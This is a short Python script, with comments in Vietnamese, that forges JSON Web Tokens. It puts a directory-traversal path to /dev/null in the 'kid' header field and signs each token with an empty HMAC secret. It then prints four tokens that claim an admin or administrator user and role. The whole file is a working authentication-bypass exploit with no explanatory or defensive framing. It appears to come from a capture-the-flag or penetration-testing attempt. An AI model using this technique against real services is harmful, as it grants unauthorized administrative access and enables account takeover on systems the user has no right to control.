import hmac
import hashlib
import base64
import json

def b64url(data):
    return base64.urlsafe_b64encode(data).replace(b'=', b'').decode('utf-8')

# Header lùi thư mục về /dev/null
header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "../../../../../../../../dev/null"
}

# Thử thay đổi CẢ tên người dùng (sub) và quyền (role)
payloads_to_try =[
    {"sub": "admin", "role": "administrator", "iat": 1772188215},
    {"sub": "administrator", "role": "administrator", "iat": 1772188215},
    {"sub": "admin", "role": "admin", "iat": 1772188215},
    {"sub": "admin", "role": "ADMIN", "iat": 1772188215},
]

h_b64 = b64url(json.dumps(header, separators=(',', ':')).encode())

for i, payload in enumerate(payloads_to_try):
    p_b64 = b64url(json.dumps(payload, separators=(',', ':')).encode())
    msg = f"{h_b64}.{p_b64}".encode()
    
    # Ký bằng secret rỗng ""
    sig = hmac.new(b"", msg, hashlib.sha256).digest()
    sig_b64 = b64url(sig)
    
    new_jwt = f"{h_b64}.{p_b64}.{sig_b64}"
    print(f"--- Payload {i+1} (sub: '{payload['sub']}', role: '{payload['role']}') ---")
    print(new_jwt)
    print()